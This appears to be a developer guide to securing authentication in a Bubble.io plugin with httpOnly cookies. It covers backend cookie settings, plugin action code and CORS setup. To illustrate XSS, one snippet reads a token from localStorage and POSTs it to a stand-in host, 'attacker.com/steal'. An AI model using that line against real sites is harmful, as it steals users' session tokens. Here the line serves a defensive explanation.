# SECURE HTTPONLY COOKIES FOR BUBBLE AUTH PLUGIN

Complete guide on implementing httpOnly cookies for maximum security.

---

## WHY HTTPONLY COOKIES ARE BETTER

### localStorage vs httpOnly Cookies Comparison

| Feature | localStorage | httpOnly Cookie |
|---------|--------------|-----------------|
| **Accessible via JavaScript** | ✅ Yes (VULNERABLE) | ❌ No (SECURE) |
| **Protected from XSS** | ❌ No | ✅ Yes |
| **Protected from CSRF** | ❌ No | ✅ Depends on SameSite |
| **Auto-sent with requests** | ❌ No (manual header) | ✅ Yes (automatic) |
| **Expires automatically** | ❌ No (manual) | ✅ Yes (Expires header) |
| **Sent over HTTPS only** | ❌ Manual | ✅ Secure flag enforces |
| **Best for auth tokens** | ❌ Not ideal | ✅ Industry standard |

---

## THE PROBLEM WITH LOCALSTORAGE

If an attacker injects malicious JavaScript (XSS attack):

```javascript
// Attacker's malicious code can steal token from localStorage
const token = localStorage.getItem('bubbleAuthEncrypted');
const userData = JSON.stringify({ token, userAgent: navigator.userAgent });

// Send to attacker's server
fetch('https://attacker.com/steal', {
  method: 'POST',
  body: userData
});
```

**Result:** Your user's JWT is compromised.

---

## THE SOLUTION: httpOnly COOKIES

```javascript
// Even if attacker injects JavaScript, they CANNOT access httpOnly cookie
const stolenToken = document.cookie; // Returns empty string!
```

**Why?** httpOnly flag prevents JavaScript from reading the cookie.

---

## HOW HTTPONLY COOKIES WORK

### Step 1: Backend Sets Cookie

Your backend (Supabase, Xano, custom API) returns this header:

```
Set-Cookie: auth_token=eyJhbGc...; 
  HttpOnly; 
  Secure; 
  SameSite=Strict; 
  Max-Age=2592000; 
  Path=/
```

**Breakdown:**
- `auth_token=eyJhbGc...` → Cookie name and JWT value
- `HttpOnly` → Prevents JavaScript access (CRITICAL)
- `Secure` → Only sent over HTTPS
- `SameSite=Strict` → Prevents CSRF attacks
- `Max-Age=2592000` → Cookie expires in 30 days
- `Path=/` → Available on all paths

### Step 2: Browser Stores Cookie

Browser **automatically** stores this cookie and attaches it to every request:

```
GET /api/user HTTP/1.1
Host: api.example.com
Cookie: auth_token=eyJhbGc...  ← Auto-attached by browser
```

### Step 3: No JavaScript Needed

Unlike localStorage, you **don't** manage cookies in JavaScript:

```javascript
// ❌ DON'T DO THIS (won't work with httpOnly)
const token = document.cookie; // Returns empty string for httpOnly cookies

// ✅ CORRECT: Browser handles it automatically
fetch('https://api.example.com/user', {
  method: 'GET',
  credentials: 'include' // Critical: tells browser to send cookies
})
.then(res => res.json())
.then(data => console.log(data)); // Browser auto-included auth_token cookie!
```

---

## IMPLEMENTATION IN BUBBLE PLUGIN

### Step 1: Backend Configuration (CRITICAL)

Your backend **must** return this header on login/signup:

#### Example: Supabase Backend

```javascript
// Your backend login endpoint
POST /auth/login
{
  "email": "user@example.com",
  "password": "password123"
}

// Backend response headers:
Set-Cookie: access_token=eyJhbGc...; HttpOnly; Secure; SameSite=Strict; Max-Age=2592000
Content-Type: application/json

// Response body:
{
  "user": {
    "id": "123",
    "email": "user@example.com",
    "name": "John Doe"
  }
}
```

**What changed from earlier approach:**
- ❌ Don't return JWT in response body
- ✅ Backend sets httpOnly cookie in header
- ✅ Response body only contains user data

#### Example: Xano Backend Setup

In Xano API builder:

```
1. Create login endpoint
2. Authenticate user
3. Create response:
   - Headers tab:
     Add "Set-Cookie": "auth_token={{jwt_token}}; HttpOnly; Secure; SameSite=Strict; Max-Age=2592000"
   - Body tab:
     Return { "user": {...} }
```

#### Example: Custom Backend (Node.js/Express)

```javascript
const express = require('express');
const jwt = require('jsonwebtoken');

app.post('/auth/login', (req, res) => {
  // Validate credentials
  const user = validateUser(req.body);
  
  if (!user) {
    return res.status(401).json({ error: 'Invalid credentials' });
  }

  // Create JWT
  const token = jwt.sign(
    { sub: user.id, email: user.email },
    process.env.JWT_SECRET,
    { expiresIn: '30d' }
  );

  // SET HTTPONLY COOKIE (not in response body!)
  res.cookie('auth_token', token, {
    httpOnly: true,        // CRITICAL: Prevents XSS theft
    secure: true,          // HTTPS only
    sameSite: 'strict',    // CSRF protection
    maxAge: 30 * 24 * 60 * 60 * 1000, // 30 days
    path: '/'
  });

  // Return user data (NOT the token)
  res.json({
    success: true,
    user: {
      id: user.id,
      email: user.email,
      name: user.name
    }
  });
});
```

---

## BUBBLE PLUGIN CODE WITH HTTPONLY COOKIES

### Updated Shared Tab Code

```html
<!-- Shared HTML Header -->

<script>
// ============================================
// HTTPONLY COOKIE AUTH STORAGE MANAGER
// ============================================

const BubbleAuthStorage = {
  // Memory storage for user data (NOT tokens)
  memory: {
    userData: null,
    isLoggedIn: false,
    sessionStart: null
  },

  // Initialize on page load
  init() {
    // Check if user is logged in
    // We do this by trying to fetch /user endpoint
    // If backend returns user data, we're authenticated
    this.checkAuthStatus();
    console.log('BubbleAuthStorage initialized');
  },

  // Check if user is authenticated
  // by attempting to fetch user data
  async checkAuthStatus() {
    try {
      const response = await fetch('/api/user', {
        method: 'GET',
        credentials: 'include' // CRITICAL: Include httpOnly cookies
      });

      if (response.ok) {
        const data = await response.json();
        this.memory.userData = data.user || data;
        this.memory.isLoggedIn = true;
        this.memory.sessionStart = Date.now();
        console.log('User authenticated');
      } else {
        this.memory.isLoggedIn = false;
        this.memory.userData = null;
      }
    } catch (error) {
      console.error('Auth check failed:', error);
      this.memory.isLoggedIn = false;
    }
  },

  // Store user data (NOT token - handled by httpOnly cookie)
  setUserData(userData) {
    this.memory.userData = userData;
    this.memory.isLoggedIn = true;
    this.memory.sessionStart = Date.now();
    console.log('User logged in:', userData);
  },

  // Get user data
  getUserData() {
    return this.memory.userData;
  },

  // Check if logged in
  isLoggedIn() {
    return this.memory.isLoggedIn === true;
  },

  // Logout: Clear memory + httpOnly cookie cleared by backend
  async logout() {
    this.memory.userData = null;
    this.memory.isLoggedIn = false;
    this.memory.sessionStart = null;

    // Optional: Call backend logout endpoint to invalidate token
    try {
      await fetch('/api/logout', {
        method: 'POST',
        credentials: 'include' // Send httpOnly cookie
      });
    } catch (error) {
      console.error('Logout request failed:', error);
    }

    console.log('User logged out');
  },

  // Make authenticated API request
  // Browser automatically includes httpOnly cookie
  async makeAuthenticatedRequest(endpoint, options = {}) {
    const defaultOptions = {
      credentials: 'include', // CRITICAL: Include httpOnly cookie
      headers: {
        'Content-Type': 'application/json',
        ...options.headers
      }
    };

    const finalOptions = { ...defaultOptions, ...options };

    try {
      const response = await fetch(endpoint, finalOptions);

      if (response.status === 401) {
        // Token expired or invalid
        this.logout();
        throw new Error('Unauthorized - session expired');
      }

      if (!response.ok) {
        const error = await response.json();
        throw new Error(error.error || 'Request failed');
      }

      return await response.json();
    } catch (error) {
      console.error('API request failed:', error);
      throw error;
    }
  }
};

// Initialize on page load
document.addEventListener('DOMContentLoaded', () => {
  BubbleAuthStorage.init();
});
</script>
```

---

### Updated Sign Up Action

```javascript
// ===== Sign Up Action (with httpOnly cookies) =====

function(properties, context) {
  const endpoint = properties.apiEndpoint;
  const method = properties.httpMethod;
  const body = properties.requestBody;
  const headers = properties.headers;
  const userFieldName = properties.userFieldName || 'user';

  const requestOptions = {
    method: method,
    credentials: 'include', // CRITICAL: Allow cookies
    headers: {
      'Content-Type': 'application/json',
      ...JSON.parse(headers || '{}')
    },
    body: body
  };

  return fetch(endpoint, requestOptions)
    .then(response => {
      if (!response.ok) {
        return response.json().then(err => {
          throw new Error(err.error || 'Sign up failed');
        });
      }
      return response.json();
    })
    .then(data => {
      const userData = data[userFieldName];

      // Store user data (NOT token - it's in httpOnly cookie)
      BubbleAuthStorage.setUserData(userData);

      // Trigger event
      context.triggerEvent('User Signed Up');

      return {
        success: true,
        userData: userData,
        errorMessage: '',
        errorCode: 0
      };
    })
    .catch(error => {
      return {
        success: false,
        userData: {},
        errorMessage: error.message,
        errorCode: 400
      };
    });
}
```

---

### Updated Log In Action

```javascript
// ===== Log In Action (with httpOnly cookies) =====

function(properties, context) {
  const endpoint = properties.apiEndpoint;
  const method = properties.httpMethod;
  const body = properties.requestBody;
  const headers = properties.headers;
  const userFieldName = properties.userFieldName || 'user';

  // Note: rememberMe is handled by backend (Max-Age header)
  // Frontend doesn't need to do anything

  const requestOptions = {
    method: method,
    credentials: 'include', // CRITICAL: Allow cookies
    headers: {
      'Content-Type': 'application/json',
      ...JSON.parse(headers || '{}')
    },
    body: body
  };

  return fetch(endpoint, requestOptions)
    .then(response => {
      if (!response.ok) {
        return response.json().then(err => {
          throw new Error(err.error || 'Login failed');
        });
      }
      return response.json();
    })
    .then(data => {
      const userData = data[userFieldName];

      // Store user data (NOT token)
      BubbleAuthStorage.setUserData(userData);

      // Trigger event
      context.triggerEvent('User Logged In');

      return {
        success: true,
        userData: userData,
        errorMessage: '',
        errorCode: 0
      };
    })
    .catch(error => {
      return {
        success: false,
        userData: {},
        errorMessage: error.message,
        errorCode: 401
      };
    });
}
```

---

### Updated Log Out Action

```javascript
// ===== Log Out Action (with httpOnly cookies) =====

function(properties, context) {
  // Call logout endpoint to invalidate token
  BubbleAuthStorage.logout()
    .then(() => {
      // Trigger event
      context.triggerEvent('User Logged Out');
    })
    .catch(error => {
      console.error('Logout error:', error);
      // Even if backend fails, clear local state
      BubbleAuthStorage.memory.isLoggedIn = false;
      context.triggerEvent('User Logged Out');
    });

  return {
    success: true
  };
}
```

---

### Updated Fetch Current User Action

```javascript
// ===== Fetch Current User Action (with httpOnly cookies) =====

function(properties, context) {
  const endpoint = properties.apiEndpoint;
  const headers = properties.headers;
  const userFieldName = properties.userFieldName || 'user';

  // Make authenticated request
  // Browser automatically includes httpOnly cookie
  return BubbleAuthStorage.makeAuthenticatedRequest(endpoint, {
    method: 'GET',
    headers: JSON.parse(headers || '{}')
  })
    .then(data => {
      const userData = data[userFieldName];

      // Update stored user data
      BubbleAuthStorage.memory.userData = userData;

      return {
        success: true,
        userData: userData,
        errorMessage: '',
        errorCode: 0
      };
    })
    .catch(error => {
      return {
        success: false,
        userData: {},
        errorMessage: error.message,
        errorCode: 500
      };
    });
}
```

---

## EXPOSED STATE PROPERTIES

With httpOnly cookies, you no longer expose the token. Instead, expose:

| Property | Type | Value |
|----------|------|-------|
| `isUserLoggedIn` | Boolean | `BubbleAuthStorage.isLoggedIn()` |
| `userData` | Object | `BubbleAuthStorage.getUserData()` |
| `sessionStart` | Number | `BubbleAuthStorage.memory.sessionStart` |
| `lastErrorMessage` | Text | From action errors |
| `lastErrorCode` | Number | From action errors |

```javascript
// Element exposed states
instance.data.isUserLoggedIn = false;
instance.data.userData = {};
instance.data.sessionStart = 0;
instance.data.lastErrorMessage = '';
instance.data.lastErrorCode = 0;

function updateState() {
  instance.data.isUserLoggedIn = BubbleAuthStorage.isLoggedIn();
  instance.data.userData = BubbleAuthStorage.getUserData() || {};
  instance.data.sessionStart = BubbleAuthStorage.memory.sessionStart || 0;
}

updateState();
setInterval(updateState, 500);
```

---

## REMEMBER ME WITH HTTPONLY COOKIES

With httpOnly cookies, "remember me" is handled entirely by the backend:

### Backend Sets Different Expiry

```javascript
// Regular login: 24 hours
res.cookie('auth_token', token, {
  maxAge: 24 * 60 * 60 * 1000 // 24 hours
});

// Remember me: 30 days
res.cookie('auth_token', token, {
  maxAge: 30 * 24 * 60 * 60 * 1000 // 30 days
});
```

**Frontend doesn't need to do anything!** The cookie automatically:
- ✅ Persists across page reloads
- ✅ Expires after max-age
- ✅ Gets cleared on browser close (if not remember me)
- ✅ Gets stored securely

---

## SECURITY COMPARISON

### With localStorage (Old Approach)

```
❌ XSS Vulnerability
   Attacker injects: const token = localStorage.getItem('token');
   
❌ Manual Encryption Required
   Need AES-256-GCM encryption/decryption code
   
❌ No Auto-Expiry
   Token stays in localStorage until manually cleared
   
❌ Vulnerable to CSRF
   Without additional headers, CSRF possible
```

### With httpOnly Cookies (New Approach - RECOMMENDED)

```
✅ XSS Protected
   JavaScript cannot access httpOnly cookie
   Even malicious code can't steal token
   
✅ No Encryption Needed
   Secure + HttpOnly flags protect it
   
✅ Auto-Expiry
   Max-Age header handles expiration
   
✅ CSRF Protected
   SameSite=Strict prevents cross-site requests
   
✅ Industry Standard
   Used by Google, Facebook, Amazon, etc.
```

---

## STEP-BY-STEP SETUP

### Step 1: Backend Configuration

1. **Supabase:** Configure session settings to return httpOnly cookies
2. **Xano:** Add Set-Cookie header in response
3. **Custom:** Use `res.cookie()` or equivalent

**Verify:** After login, check browser DevTools:
- Application → Cookies
- Should see `auth_token` cookie marked as "HttpOnly"

### Step 2: Bubble Plugin Code

1. Go to **Shared** tab → Add the httpOnly cookie storage code
2. Go to **Actions** tab → Update each action with `credentials: 'include'`
3. Go to **Elements** tab → Expose state properties (NO token property)

### Step 3: Test

```
1. Sign up → Should see auth_token cookie in DevTools
2. Refresh page → Should still be logged in
3. Check DevTools console → Should see "User authenticated"
4. Try to access token in console: document.cookie → Empty!
5. Log out → Cookie should be cleared
```

---

## CORS CONFIGURATION

Your backend must handle CORS for credentials:

### Express/Node.js

```javascript
const cors = require('cors');

app.use(cors({
  origin: 'https://yourapp.bubbleapps.io',
  credentials: true // CRITICAL: Allow credentials
}));
```

### .NET/C#

```csharp
builder.Services.AddCors(options =>
{
    options.AddPolicy("AllowBubble", builder =>
    {
        builder.WithOrigins("https://yourapp.bubbleapps.io")
               .AllowCredentials()
               .AllowAnyHeader()
               .AllowAnyMethod();
    });
});
```

### Python/Flask

```python
from flask_cors import CORS

CORS(app, 
     origins=['https://yourapp.bubbleapps.io'],
     supports_credentials=True)
```

---

## CHECKLISTS

### Before Going Live

- [ ] Backend returns Set-Cookie header with HttpOnly flag
- [ ] Backend sets Secure flag (HTTPS only)
- [ ] Backend sets SameSite=Strict
- [ ] Backend sets Max-Age for expiry
- [ ] CORS allows credentials from Bubble domain
- [ ] All fetch() calls have `credentials: 'include'`
- [ ] No JWT exposed in response body
- [ ] No JWT stored in localStorage
- [ ] No JWT logged to console
- [ ] Logout endpoint clears cookie

### XSS Security

- [ ] No tokens in DOM
- [ ] Error messages sanitized
- [ ] No eval() or innerHTML with user data
- [ ] Content Security Policy configured
- [ ] All scripts from trusted sources

---

## COMPARISON TABLE: STORAGE APPROACHES

| Approach | localStorage | Encrypted localStorage | httpOnly Cookies |
|----------|--------------|----------------------|-----------------|
| **XSS Protected** | ❌ No | ⚠️ Partial | ✅ Yes |
| **Secure to HTTPS** | ❌ Manual | ❌ Manual | ✅ Automatic |
| **Auto-Expiry** | ❌ No | ❌ No | ✅ Yes |
| **CSRF Protected** | ❌ No | ❌ No | ✅ Yes |
| **Complexity** | Low | High | Low |
| **Recommended** | ❌ No | ⚠️ Maybe | ✅ YES |

---

## RECOMMENDATION

**Use httpOnly Cookies (THIS APPROACH)** because:

1. **Simplest:** No encryption/decryption needed
2. **Most Secure:** XSS, CSRF, and other attacks mitigated
3. **Industry Standard:** Google, AWS, Stripe all use this
4. **Auto-Management:** Browser handles everything
5. **Less Code:** No need for crypto libraries

---

**Document Version:** 1.0  
**Recommended Approach:** httpOnly Cookies  
**Last Updated:** February 2026
